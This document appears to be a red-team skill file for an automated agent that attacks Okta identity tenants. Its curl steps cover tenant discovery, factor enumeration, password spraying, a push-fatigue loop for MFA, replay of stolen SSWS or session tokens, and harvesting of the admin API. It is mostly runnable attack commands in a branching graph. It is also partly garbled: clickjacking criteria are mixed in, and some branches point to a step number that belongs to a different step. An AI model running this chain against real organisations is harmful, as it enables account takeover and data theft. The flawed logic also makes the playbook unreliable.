---
name: okta-attack
description: Okta-as-IdP red-team attack chain — tenant discovery, user enumeration, authentication flow analysis, password spray, MFA bypass, admin API exploitation. Distinct endpoints and rate-limiting. Use when `<tenant>.okta.com` or similar detected.
sources: public-okta-docs, idp-redteam-knowledge, disclosed-incidents
report_count: 8
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "DNS resolves to <tenant>.okta.com, okta-emea.com, or oktapreview.com"
  - "Login flow redirects to okta.com/login or /app/<app_id>/sso/saml"
  - "TLS cert contains *.okta.com SAN"
  - "Identity fabric shows Okta as IdP for corporate app"
requires:
  - "Target serves HTML with authenticated state-changing actions"
  - "Okta tenant accessible from testing environment"
skip_if:
  - "Target is Entra ID (use m365-entra-attack instead)"
  - "Target is API-only (no HTML endpoints)"
  - "All sensitive pages use SAML with signatures only"
related_skills:
  m365-entra-attack: "Okta-as-IdP for M365 in hybrid orgs"
  hunt-saml: "Okta SAML SP exploitation for federated apps"
  hunt-oauth: "OIDC redirect_uri tampering and state attacks"

## GRAPH

### 1. TENANT_DISCOVERY
type: probe
action: "Identify Okta tenant via DNS, HTTP redirects, or CNAME"
run: |
  # DNS subdomain guess based on brand patterns
  for tenant in $(echo $TARGET | sed 's/^www\.//;s/\.//g'); do
    for region in okta okta-emea oktapreview; do
      host="$tenant.$region.com"
      curl -sk -o /dev/null -w "%{http_code}" "https://$host/"
    done
  done
  # Follow login redirect
  curl -skL -o /dev/null -w "%{redirect_url}" "https://$TARGET/login"
pass: "Found non-404 okta.com subdomain OR login redirects to okta.com" → 2. FACTOR_ENUM
fail: "No okta.com endpoints found" → 5. NOT_VULNERABLE
note: "Tenant confirmation is prerequisite for all Okta attacks"

### 2. FACTOR_ENUM
type: detect
action: "Discover available MFA factors via authn API"
run: |
  curl -sk -X POST "https://<tenant>.okta.com/api/v1/authn" \
    -H "Content-Type: application/json" \
    -d '{"username":"<valid_user>","password":"_test_invalid_pw"}' | python3 -m json.tool
  # Extract factor types from _embedded.factors array
pass: "MFA_REQUIRED with push/sms/webauthn/totp factors" → 3. PASSWORD_SPRAY
fail: "No MFA factors or API blocked" → 5. NOT_VULNERABLE
note: "Identify phishing-resistant (webauthn) vs bypassable (push/sms) factors"

### 3. PASSWORD_SPRAY
type: attack
action: "Spray passwords with Okta lockout discipline (≤2/user)"
run: |
  # Same authn endpoint as enumeration
  curl -sk -X POST "https://<tenant>.okta.com/api/v1/authn" \
    -H "Content-Type: application/json" \
    -d '{"username":"<password_list_user>","password":"<password>"}'
  # Watch for 200 status=MFA_REQUIRED (valid password)
pass: "200 MFA_REQUIRED → valid password found" → 4. MFA_BYPASS
fail: "401 E0000004 or 429 rate-limit" → 6. LOCKOUT_EXCEEDED
note: "Okta default 10 fails → lockout; use ≤2 attempts per engagement"

### 4. MFA_BYPASS
type: attack
action: "Bypass MFA using push fatigue or token replay"
run: |
  # Push fatigue (if push factor available)
  for i in {1..10}; do
    curl -sk -X POST "https://<tenant>.okta.com/api/v1/authn/factors/<push_id>/verify" \
      -H "Content-Type: application/json" \
      -d '{"stateToken":"<from_authn>"}'
  done
  # Or use pre-captured session token if available
  curl -sk -H "Authorization: SSWS <stolen_token>" "https://<tenant>.okta.com/api/v1/users/me"
pass: "MFA challenge bypassed or session token stolen" → 5. ADMIN_ACCESS
fail: "MFA still required" → 6. LOCKOUT_EXCEEDED
note: "Push fatigue OOS for most engagements; document vector only"

### 5. ADMIN_ACCESS
type: attack
action: "Escalate to admin via session token or SSWS token"
run: |
  # If session token obtained
  curl -sk -H "Authorization: Bearer <session_token>" "https://<tenant>.okta.com/api/v1/users/me"
  # If SSWS token via admin compromise
  curl -sk -H "Authorization: SSWS <admin_token>" "https://<tenant>.okta.com/api/v1/users"
pass: "Admin API access achieved" → 7. WRITE_FINDING
fail: "Token invalid or insufficient privileges" → 6. LOCKOUT_EXCEEDED
note: "Harvest user list, groups, apps, and audit logs"

### 6. LOCKOUT_EXCEEDED
type: report
severity: none
action: "Account locked - move to next target"

### 7. WRITE_FINDING
type: report
severity: High
title: "Okta Attack Chain — {tenant} compromised via {vector}"
evidence:
  - "Valid password sprayed for user <user>"
  - "MFA bypassed or session token captured"
  - "Admin API access achieved with SSWS token"
  - "Federated app list extracted"
note: "Severity Critical if admin token obtained; High for user-level compromise"

## PAYLOADS

- Tenant discovery: DNS subdomain brute, HTTP redirect analysis, CNAME lookups
- Authn API exploitation: user existence (hardened), factor enumeration, password spray
- MFA bypass: push fatigue (OOS), session token replay, FastPass device trust abuse
- Admin API: user/group/app enumeration, audit log extraction, SAML metadata harvest
- Phishing: redirect_uri tampering, EvilProxy AiTM, FastPass impersonation

## VALIDATION

Before reporting, confirm ALL three:
1. Valid Okta tenant identified via DNS or HTTP redirect to <tenant>.okta.com
2. Authentication flow successfully completed: password → MFA challenge → session token (or admin token via legitimate compromise)
3. Evidence of post-exploitation access: admin API call returning data or federated app list showing blast radius

False positives:
- Public read-only pages without auth = not target
- API-only endpoints = not clickjackable
- Header checks only = incomplete validation

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| Okta user credential via spray | hunt-saml | Mint SAML assertions for all federated apps |
| Admin SSWS token | m365-entra-attack | Bypass Entra MFA via Okta federation |
| OIDC redirect_uri open | hunt-oauth | Hijack auth codes and state parameters |
| FastPass device trust | hunt-mfa-bypass | Clone trusted device for persistent bypass |
| Tenant discovery | hunt-subdomain | Claim abandoned dev tenant for persistence |

## REFERENCES

- Okta security advisories (CVE-2024-0981, CVE-2024-10327)
- Scattered Spider/CISA AA23-320A campaign analysis
- Okta cross-tenant impersonation prevention guide
- Okta admin API documentation (public)
- HAR-file replay attack patterns from support breach

---